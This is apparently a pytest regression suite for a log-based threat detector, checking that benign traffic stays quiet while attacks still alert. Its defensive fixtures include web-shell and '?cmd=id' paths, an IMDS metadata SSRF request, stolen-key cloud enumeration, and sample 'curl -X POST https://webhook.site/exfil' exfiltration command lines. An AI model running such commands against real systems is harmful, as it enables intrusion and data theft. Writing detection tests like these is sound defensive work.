"""Regression tests for real-world false-positive hygiene and native Zeek ASCII TSV parsing.

Each test locks down an empirical false positive or parser gap discovered while benchmarking
`artex-hunt scan` untouched against 615,169 uncurated public production & enterprise events
(Elastic Nginx/Apache access logs, Brimdata WRCCDC Zeek http/ssl/dns logs, flaws.cloud CloudTrail,
and OTRF Windows Sysmon logs).
"""

from __future__ import annotations

import json
from datetime import datetime, timedelta, timezone
from pathlib import Path

from artex_defense.detectors import scan_telemetry_file
from artex_defense.parsers import detect_log_format, parse_auto


def _iso(base: datetime, offset_s: float) -> str:
    return (base + timedelta(seconds=offset_s)).strftime("%Y-%m-%dT%H:%M:%S") + "Z"


def test_public_files_script_downloads_do_not_trigger_webshell_but_cms_or_exec_do(tmp_path: Path) -> None:
    # Benign public downloads of .py/.sh scripts under /files/ -> 0 FP
    benign = tmp_path / "benign_files_downloads.jsonl"
    benign.write_text(
        "\n".join(
            [
                json.dumps(
                    {
                        "timestamp": "2026-12-01T01:00:00Z",
                        "surface": "web_portal",
                        "source_host": "46.32.254.207",
                        "event_type": "http",
                        "http_method": "GET",
                        "http_path": "/files/fastest_sites/fastest_sites-20110317.py",
                        "status_code": 200,
                    }
                ),
                json.dumps(
                    {
                        "timestamp": "2026-12-01T01:00:05Z",
                        "surface": "web_portal",
                        "source_host": "82.127.237.118",
                        "event_type": "http",
                        "http_method": "GET",
                        "http_path": "/files/wifipencap.sh",
                        "status_code": 200,
                    }
                ),
            ]
        )
        + "\n",
        encoding="utf-8",
    )
    assert scan_telemetry_file(benign) == []

    # True positives: PHP under /files/, .sh under wp-content/uploads/, or ?cmd= execution -> STILL CAUGHT
    for label, method, path in [
        ("php", "GET", "/files/avatars/shell.php"),
        ("cms_sh", "GET", "/wp-content/uploads/2026/12/stage.sh"),
        ("exec_q", "GET", "/files/util.py?cmd=id"),
        ("put_py", "PUT", "/files/drop.py"),
    ]:
        tp = tmp_path / f"tp_{label}.jsonl"
        tp.write_text(
            json.dumps(
                {
                    "timestamp": "2026-12-01T01:05:00Z",
                    "surface": "web_portal",
                    "source_host": "198.51.100.77",
                    "event_type": "http",
                    "http_method": method,
                    "http_path": path,
                    "status_code": 200,
                }
            )
            + "\n",
            encoding="utf-8",
        )
        cands = scan_telemetry_file(tp)
        assert cands and any("web_ssrf_or_upload_webshell" in c.reasons for c in cands), label


def test_blog_debugging_slug_does_not_trigger_sensitive_web_pivot(tmp_path: Path) -> None:
    p = tmp_path / "benign_googlebot_debug_article.jsonl"
    base = datetime(2026, 12, 1, 2, 0, 0, tzinfo=timezone.utc)
    rows = [
        ("/blog/geekery/old-broken-1", 404),
        ("/blog/geekery/old-broken-2", 404),
        ("/blog/geekery/old-broken-3", 404),
        ("/blog/geekery/debugging-java-performance.html", 200),
        ("/blog/geekery/admin-guide-intro.html", 200),
    ]
    p.write_text(
        "\n".join(
            json.dumps(
                {
                    "timestamp": _iso(base, i * 10),
                    "surface": "web_portal",
                    "source_host": "66.249.73.135",
                    "event_type": "http",
                    "http_method": "GET",
                    "http_path": path,
                    "status_code": code,
                }
            )
            for i, (path, code) in enumerate(rows)
        )
        + "\n",
        encoding="utf-8",
    )
    cands = scan_telemetry_file(p)
    assert all("web_error_correction_pivot" not in c.reasons for c in cands)


def test_browser_static_asset_page_loads_and_nat_apt_patch_drift_produce_zero_fp(tmp_path: Path) -> None:
    # 1. Browser loading 20 static CSS/PNG/JS/TTF assets in 2s -> 0 FP
    base = datetime(2026, 12, 1, 3, 0, 0, tzinfo=timezone.utc)
    assets_path = tmp_path / "benign_browser_assets.jsonl"
    assets = [
        ("/presentations/demo/", 200),
        *[
            (f"/presentations/demo/assets/img_{i}.png" if i % 2 == 0 else f"/presentations/demo/css/s_{i}.css", 200)
            for i in range(20)
        ],
    ]
    assets_path.write_text(
        "\n".join(
            json.dumps(
                {
                    "timestamp": _iso(base, i * 0.1),
                    "surface": "web_portal",
                    "source_host": "86.76.247.183",
                    "event_type": "http",
                    "http_method": "GET",
                    "http_path": path,
                    "user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
                    "status_code": code,
                }
            )
            for i, (path, code) in enumerate(assets)
        )
        + "\n",
        encoding="utf-8",
    )
    assert scan_telemetry_file(assets_path) == []

    # 2. Corporate NAT running 3 minor patch versions of Debian APT-HTTP/1.3 hitting 1 broken mirror URL -> 0 FP
    apt_path = tmp_path / "benign_nat_apt_mirror.jsonl"
    apt_uas = [
        "Debian APT-HTTP/1.3 (0.8.16~exp12ubuntu10.16)",
        "Debian APT-HTTP/1.3 (0.8.16~exp12ubuntu10.17)",
        "Debian APT-HTTP/1.3 (0.8.16~exp12ubuntu10.22)",
    ]
    apt_rows = []
    t = 0.0
    for cycle in range(2):
        for j in range(4):
            apt_rows.append(
                {
                    "timestamp": _iso(base, t),
                    "surface": "web_portal",
                    "source_host": "80.91.33.133",
                    "event_type": "http",
                    "http_method": "GET",
                    "http_path": "/downloads/product_1",
                    "user_agent": apt_uas[(cycle * 4 + j) % len(apt_uas)],
                    "status_code": 404,
                }
            )
            t += 1.0
        t += 28.0
    apt_path.write_text("\n".join(json.dumps(r) for r in apt_rows) + "\n", encoding="utf-8")
    assert scan_telemetry_file(apt_path) == []


def test_raw_dns_and_ssl_browsing_bursts_do_not_trigger_think_act_bimodal(tmp_path: Path) -> None:
    # Browser opening 5 TLS handshakes, pausing 25s to read, opening 5 more TLS handshakes -> no think_act FP
    base = datetime(2026, 12, 1, 4, 0, 0, tzinfo=timezone.utc)
    ssl_path = tmp_path / "benign_zeek_ssl_browsing.log"
    domains = [
        "www.google.com",
        "apis.google.com",
        "www.gstatic.com",
        "github.com",
        "avatars.githubusercontent.com",
        "duckduckgo.com",
        "addons.mozilla.org",
        "tiles.services.mozilla.com",
        "docs.python.org",
        "pypi.org",
    ]
    lines = [
        "#separator \\x09",
        "#set_separator\t,",
        "#empty_field\t(empty)",
        "#unset_field\t-",
        "#path\tssl",
        "#fields\tts\tuid\tid.orig_h\tid.orig_p\tid.resp_h\tid.resp_p\tversion\tserver_name",
    ]
    t = 0.0
    for idx, dom in enumerate(domains):
        ts_epoch = (base + timedelta(seconds=t)).timestamp()
        lines.append(f"{ts_epoch:.6f}\tC{idx}\t10.47.6.100\t50{idx:03d}\t198.51.100.{idx+1}\t443\tTLSv13\t{dom}")
        t += 25.0 if idx == 4 else 0.4
    ssl_path.write_text("\n".join(lines) + "\n", encoding="utf-8")

    assert detect_log_format(lines) == "zeek_tsv"
    parsed = parse_auto(ssl_path)
    assert len(parsed) == 10
    assert parsed[0]["appliance"] == "zeek_ssl"
    assert parsed[0]["dest_host"] == "www.google.com"

    cands = scan_telemetry_file(ssl_path)
    assert all("think_act_bimodal_cadence" not in c.reasons for c in cands)
    assert all(c.alert_tier != "alert" for c in cands)


def test_aws_web_console_hydration_and_nosuch_errors_produce_zero_alerts_while_spoofed_akia_still_alerts(
    tmp_path: Path,
) -> None:
    # 1. Benign interactive AWS Web Console session (ASIA... + sessionContext + NoSuchEntity/NotFound/InvalidParam) -> 0 alerts
    console_records = []
    specs = [
        ("iam.amazonaws.com", "GetAccountPasswordPolicy", "console.amazonaws.com", "NoSuchEntityException"),
        ("iam.amazonaws.com", "GetAccountSummary", "console.amazonaws.com", None),
        ("s3.amazonaws.com", "GetBucketReplication", "[aws-internal/3]", "ReplicationConfigurationNotFoundError"),
        ("s3.amazonaws.com", "GetBucketPolicy", "[S3Console/0.4]", "NoSuchBucketPolicy"),
        ("s3.amazonaws.com", "GetBucketTagging", "[S3Console/0.4]", "NoSuchTagSet"),
        ("ec2.amazonaws.com", "DescribeInstances", "console.ec2.amazonaws.com", None),
        ("ec2.amazonaws.com", "DescribeVolumes", "console.ec2.amazonaws.com", None),
        ("ec2.amazonaws.com", "DescribeSnapshots", "console.ec2.amazonaws.com", None),
        ("ec2.amazonaws.com", "DescribeAvailabilityZones", "console.ec2.amazonaws.com", None),
        ("lambda.amazonaws.com", "ListFunctions20150331", "console.amazonaws.com", None),
        ("kms.amazonaws.com", "ListAliases", "console.amazonaws.com", None),
        ("cloudtrail.amazonaws.com", "DescribeTrails", "console.amazonaws.com", None),
        ("ec2.amazonaws.com", "CreateSecurityGroup", "console.ec2.amazonaws.com", "Client.InvalidParameterValue"),
    ]
    for src, name, ua, err in specs:
        rec = {
            "eventTime": "2026-12-01T05:00:00Z",
            "eventSource": src,
            "eventName": name,
            "sourceIPAddress": "198.51.100.88",
            "userAgent": ua,
            "userIdentity": {
                "type": "Root",
                "arn": "arn:aws:iam::111122223333:root",
                "accessKeyId": "ASIAEXAMPLECONSOLEKEY",
                "sessionContext": {"attributes": {"mfaAuthenticated": "true", "creationDate": "2026-12-01T04:55:00Z"}},
            },
        }
        if err:
            rec["errorCode"] = err
        console_records.append(rec)
    benign_ct = tmp_path / "benign_aws_console.json"
    benign_ct.write_text(json.dumps({"Records": console_records}), encoding="utf-8")

    parsed_ct = parse_auto(benign_ct)
    assert parsed_ct[0]["status_code"] == 404  # NoSuchEntityException -> 404, NOT 403
    assert parsed_ct[2]["status_code"] == 404  # ReplicationConfigurationNotFoundError -> 404, NOT 403
    assert parsed_ct[-1]["status_code"] == 400  # Client.InvalidParameterValue -> 400, NOT 403

    console_cands = scan_telemetry_file(benign_ct)
    assert all(c.alert_tier != "alert" for c in console_cands), f"Unexpected AWS Console alerts: {console_cands}"
    for banned in (
        "cloud_ec2_userdata_or_ssm_burst",
        "cloud_stolen_key_multi_service_enum",
        "cloud_secret_search_or_dryrun_burst",
        "ua_diversity_on_errors",
    ):
        assert all(banned not in c.reasons for c in console_cands), f"FP reason {banned} fired on AWS Console"

    # 2. Anti-evasion TP: Stolen static AKIA key spoofing `User-Agent: console.amazonaws.com` -> STILL CAUGHT!
    spoof_records = []
    for src, name in [
        ("sts.amazonaws.com", "GetCallerIdentity"),
        ("iam.amazonaws.com", "ListUsers"),
        ("iam.amazonaws.com", "ListRoles"),
        ("s3.amazonaws.com", "ListBuckets"),
        ("ec2.amazonaws.com", "DescribeInstances"),
        ("ec2.amazonaws.com", "DescribeSnapshots"),
        ("secretsmanager.amazonaws.com", "ListSecrets"),
        ("kms.amazonaws.com", "ListKeys"),
        ("lambda.amazonaws.com", "ListFunctions"),
        ("ssm.amazonaws.com", "DescribeParameters"),
    ]:
        spoof_records.append(
            {
                "eventTime": "2026-12-01T05:10:00Z",
                "eventSource": src,
                "eventName": name,
                "sourceIPAddress": "203.0.113.99",
                "userAgent": "console.amazonaws.com",
                "userIdentity": {
                    "type": "IAMUser",
                    "arn": "arn:aws:iam::111122223333:user/ci-deployer",
                    "accessKeyId": "AKIASTOLENSTATICKEY99",
                },
            }
        )
    spoof_ct = tmp_path / "spoofed_akia_console_ua_tp.json"
    spoof_ct.write_text(json.dumps({"Records": spoof_records}), encoding="utf-8")
    spoof_cands = scan_telemetry_file(spoof_ct)
    spoof_reasons = {r for c in spoof_cands for r in c.reasons}
    assert "cloud_stolen_key_multi_service_enum" in spoof_reasons
    assert "cloud_ec2_userdata_or_ssm_burst" in spoof_reasons
    assert any(c.alert_tier == "alert" for c in spoof_cands)


def test_all_sigma_rules_have_deep_advisory_references() -> None:
    """Every Sigma rule must cite specific advisory/repository paths rather than bare publisher homepages."""
    from urllib.parse import urlparse
    import yaml

    sigma_dir = Path(__file__).resolve().parent.parent / "rules" / "sigma"
    rules = sorted(sigma_dir.glob("*.yml"))
    assert len(rules) >= 21
    shallow_paths = {"", "security-labs", "blog", "en-us/security/blog", "blog/topics/threat-intelligence"}
    for rule_path in rules:
        doc = yaml.safe_load(rule_path.read_text(encoding="utf-8"))
        refs = doc.get("references") or []
        assert refs, f"{rule_path.name} missing references"
        for ref in refs:
            parsed = urlparse(str(ref))
            assert parsed.scheme == "https", f"Non-HTTPS ref in {rule_path.name}: {ref}"
            assert parsed.path.strip("/") not in shallow_paths, f"Shallow homepage ref in {rule_path.name}: {ref}"


def test_splunk_and_databricks_durable_top5_packs_pass_hygiene() -> None:
    """Verify Top-5 durable Splunk SPL and Databricks SQL packs cover all 5 pillars with valid escaping."""
    import re

    queries_dir = Path(__file__).resolve().parent.parent / "rules" / "queries"
    spl_path = queries_dir / "splunk_durable_aof_detections.spl"
    sql_path = queries_dir / "databricks_durable_aof_detections.sql"
    assert spl_path.exists() and sql_path.exists()

    spl = spl_path.read_text(encoding="utf-8")
    sql = sql_path.read_text(encoding="utf-8")

    expected_detections = (
        "aof_canary_tripwire",
        "cloud_multi_identity_from_single_ip",
        "cloud_ec2_role_external_replay",
        "cloud_stolen_key_burst_or_denied_sweep",
        "endpoint_volatile_suid_staging",
        "endpoint_web_parent_shell_spawn",
    )
    for det in expected_detections:
        assert det in spl, f"Missing {det} in Splunk durable pack"
        assert det in sql, f"Missing {det} in Databricks durable pack"

    # Splunk match(field, "...") string literals require double-escaped regex tokens (\\d, \\s, \\b, \\., \\n)
    for m in re.finditer(r'match\([^,]+,\s*"([^"]+)"\)', spl):
        pattern_lit = m.group(1)
        assert not re.search(r"(?<!\\)\\[dsbnwDSBNW.]", pattern_lit), (
            f"Single-escaped regex token in Splunk match(): {pattern_lit}"
        )

    # Confirm both packs enforce authoritative AWS Console sessionContext + non-AKIA hygiene
    assert "sessionContext.attributes.creationDate" in spl and "^AKIA" in spl
    assert "session_creation_date IS NOT NULL" in sql and "AKIA%" in sql


def test_noise_reduction_hunt_only_kc_long_and_404_mcp_census(tmp_path: Path) -> None:
    """Multi-tenant noise reduction regressions grounded in live passive-sensor telemetry:
    1. 404-only GET /mcp + /sse internet census bots (e.g. Infrawatch) stay in `hunt` tier (risk=60),
       while live non-404 (200/401/405) or POST MCP/GraphQL engagement elevates to `alert` tier (risk=80).
    2. Repeated single-surface `hunt`-only windows (e.g. twice-daily Go-http-client open-proxy sweeps)
       do NOT stitch into KC-* or KC-LONG-* storylines, while alert-tier or cross-surface windows still do.
    """
    from datetime import datetime, timezone

    from artex_defense.detectors import correlate_kill_chains
    from artex_defense.schemas import CadenceStats, CandidateWindow

    # 1a. 404-only GET /mcp + /sse census scan -> hunt tier (60), never alert tier
    census_events = [
        {
            "timestamp": f"2026-12-03T05:09:3{i}Z",
            "surface": "web_portal",
            "source_host": "198.51.100.112",
            "actor": "198.51.100.112",
            "dest_host": "app.corp.local",
            "event_type": "http",
            "http_method": "GET",
            "http_path": p,
            "user_agent": "Mozilla/5.0 (compatible; Infrawatch/1.0; +https://infrawat.ch/)",
            "status_code": 404,
        }
        for i, p in enumerate(["/api/mcp", "/mcp", "/sse"])
    ]
    p_census = tmp_path / "mcp_404_census.jsonl"
    p_census.write_text("\n".join(json.dumps(e) for e in census_events) + "\n", encoding="utf-8")
    c_census = scan_telemetry_file(p_census)
    assert len(c_census) == 1
    assert c_census[0].reasons == ["graphql_or_ai_mcp_discovery_probe"]
    assert c_census[0].risk_score == 60
    assert c_census[0].alert_tier == "hunt"

    # 1b. Live MCP surface engagement (401/200 or POST) -> alert tier (80)
    live_mcp_events = [
        {**census_events[0], "status_code": 404},
        {**census_events[1], "http_method": "POST", "status_code": 200},
    ]
    p_live = tmp_path / "mcp_live_engagement.jsonl"
    p_live.write_text("\n".join(json.dumps(e) for e in live_mcp_events) + "\n", encoding="utf-8")
    c_live = scan_telemetry_file(p_live)
    assert len(c_live) == 1
    assert "graphql_or_ai_mcp_discovery_probe" in c_live[0].reasons
    assert "ai_mcp_live_surface_engagement" in c_live[0].reasons
    assert c_live[0].risk_score == 80
    assert c_live[0].alert_tier == "alert"

    # 2a. Repeated single-surface hunt-only windows (12h apart) -> 0 KC-LONG storylines
    cad = CadenceStats(
        event_count=8,
        window_seconds=2.0,
        events_per_minute=240.0,
        error_count=8,
        error_ratio=1.0,
        unique_targets=2,
    )
    h1 = CandidateWindow(
        window_id="W001-proxy",
        start_time=datetime(2026, 12, 3, 8, 4, 20, tzinfo=timezone.utc),
        end_time=datetime(2026, 12, 3, 8, 4, 21, tzinfo=timezone.utc),
        surface="web_portal",
        source_host="198.51.100.196",
        actor="198.51.100.196",
        reasons=["agentic_user_agent_burst"],
        matched_indicators=["agentic_ua:Go-http-client/1.1"],
        risk_score=60,
        alert_tier="hunt",
        cadence=cad,
        sample_events=[],
    )
    h2 = h1.model_copy(
        update={
            "window_id": "W002-proxy",
            "start_time": datetime(2026, 12, 3, 20, 7, 37, tzinfo=timezone.utc),
            "end_time": datetime(2026, 12, 3, 20, 7, 38, tzinfo=timezone.utc),
        }
    )
    assert correlate_kill_chains([h1, h2]) == []

    # 2b. Short-horizon single-surface hunt-only windows (10m apart) -> 0 KC storylines
    h3 = h1.model_copy(
        update={
            "window_id": "W003-proxy",
            "start_time": datetime(2026, 12, 3, 8, 14, 20, tzinfo=timezone.utc),
            "end_time": datetime(2026, 12, 3, 8, 14, 21, tzinfo=timezone.utc),
        }
    )
    assert correlate_kill_chains([h1, h3]) == []

    # 2c. Once at least one window is alert-tier, KC-LONG-* still stitches across the 12h gap
    a2 = h2.model_copy(update={"risk_score": 85, "alert_tier": "alert", "reasons": ["web_ssrf_or_upload_webshell"]})
    chains = correlate_kill_chains([h1, a2])
    assert len(chains) == 1 and chains[0].storyline_id == "KC-LONG-001"


def test_scanner_allowlist_recon_suppression_and_webhook_dev_browser_guard(tmp_path: Path) -> None:
    """Multi-tenant Phase-1 benchmark bug fixes + bypass resistance:
    1. `--scanner-ip` suppresses expected authorized-scanner recon signals (OpenAPI/Swagger, 404/405/415,
       nonexistent canary checks), while STILL alerting if that same scanner IP attempts SSRF or hits a canary.
    2. Interactive dev browsers (`chrome.exe`, `postman`) on workstations visiting `webhook.site`/`requestbin`
       produce 0 FPs, while servers, CLI tools (`curl`), headless browsers (`--headless`), and OAST domains
       (`oast.live`, `interact.sh`) still alert immediately.
    """
    base_ts = "2026-12-03T20:00:0"

    # 1a. Allowlisted weekly Nessus/Qualys web scan -> 0 FP when authorized_scanner_ips includes scanner CIDR
    scanner_events = [
        {
            "timestamp": f"{base_ts}{i}Z",
            "surface": "web_portal",
            "source_host": "198.51.100.205",
            "actor": "198.51.100.205",
            "dest_host": "api.tenant.example",
            "event_type": "http",
            "http_method": m,
            "http_path": p,
            "user_agent": "Mozilla/5.0 (compatible; Nessus/10.7)",
            "status_code": sc,
        }
        for i, (m, p, sc) in enumerate(
            [
                ("GET", "/openapi.json", 200),
                ("GET", "/swagger.json", 200),
                ("POST", "/api/v1/users", 415),
                ("DELETE", "/api/v1/admin", 405),
                ("GET", "/api/v1/nonexistent-check-01", 404),
                ("GET", "/api/v1/nonexistent-check-02", 404),
            ]
        )
    ]
    p_scan = tmp_path / "allowlisted_nessus.jsonl"
    p_scan.write_text("\n".join(json.dumps(e) for e in scanner_events) + "\n", encoding="utf-8")
    # Without allowlist -> fires Risk 100
    assert any(c.alert_tier == "alert" for c in scan_telemetry_file(p_scan))
    # With allowlist -> 0 FPs
    assert scan_telemetry_file(p_scan, authorized_scanner_ips=["198.51.100.205"]) == []

    # 1b. Compromised allowlisted scanner attempting IMDS SSRF -> STILL alerts!
    comp_events = scanner_events + [
        {
            "timestamp": "2026-12-03T20:00:09Z",
            "surface": "web_portal",
            "source_host": "198.51.100.205",
            "actor": "198.51.100.205",
            "dest_host": "api.tenant.example",
            "event_type": "http",
            "http_method": "GET",
            "http_path": "/api/fetch?url=http://169.254.169.254/latest/meta-data/",
            "user_agent": "Mozilla/5.0 (compatible; Nessus/10.7)",
            "status_code": 200,
        }
    ]
    p_comp = tmp_path / "compromised_scanner.jsonl"
    p_comp.write_text("\n".join(json.dumps(e) for e in comp_events) + "\n", encoding="utf-8")
    c_comp = scan_telemetry_file(p_comp, authorized_scanner_ips=["198.51.100.205"])
    assert len(c_comp) == 1
    assert "web_ssrf_or_upload_webshell" in c_comp[0].reasons
    assert c_comp[0].alert_tier == "alert"

    # 2a. Benign dev workstation interactive browser/Postman -> webhook.site -> 0 FP
    benign_wh = [
        {
            "timestamp": "2026-12-03T20:05:01Z",
            "surface": "web_portal",
            "source_host": "wkstn-dev-01",
            "actor": "jdev",
            "dest_host": "webhook.site",
            "event_type": "http",
            "http_method": "GET",
            "http_path": "/test-hook",
            "process": "chrome.exe",
            "status_code": 200,
        },
        {
            "timestamp": "2026-12-03T20:05:05Z",
            "surface": "web_portal",
            "source_host": "laptop-eng-04",
            "actor": "jdev",
            "dest_host": "requestbin.com",
            "event_type": "http",
            "http_method": "POST",
            "http_path": "/r/abc123",
            "process": "Postman.exe",
            "status_code": 200,
        },
    ]
    p_wh_tn = tmp_path / "dev_webhook_tn.jsonl"
    p_wh_tn.write_text("\n".join(json.dumps(e) for e in benign_wh) + "\n", encoding="utf-8")
    assert scan_telemetry_file(p_wh_tn) == []

    # 2b. Bypass resistance: server->webhook.site, workstation curl->webhook.site,
    #     workstation headless chrome->webhook.site, and workstation chrome->oast.live MUST ALL ALERT!
    malicious_wh_cases = [
        ("srv_wh", "app-prod-01", "chrome.exe", "webhook.site", ""),
        ("ws_curl", "wkstn-dev-01", "curl", "webhook.site", "curl -X POST https://webhook.site/exfil"),
        ("ws_headless", "wkstn-dev-01", "chrome.exe", "webhook.site", "chrome.exe --headless --dump-dom https://webhook.site/x"),
        ("ws_oast", "wkstn-dev-01", "chrome.exe", "abc123.oast.live", ""),
    ]
    for name, host, proc, dest, cmd in malicious_wh_cases:
        ev = {
            "timestamp": "2026-12-03T20:10:01Z",
            "surface": "web_portal",
            "source_host": host,
            "actor": "user1",
            "dest_host": dest,
            "event_type": "http",
            "http_method": "POST",
            "http_path": "/exfil",
            "process": proc,
            "command_line": cmd,
            "status_code": 200,
        }
        p_tp = tmp_path / f"{name}.jsonl"
        p_tp.write_text(json.dumps(ev) + "\n", encoding="utf-8")
        c_tp = scan_telemetry_file(p_tp)
        assert any("webhook_exfil_egress" in c.reasons and c.alert_tier == "alert" for c in c_tp), f"Missed {name}: {c_tp}"
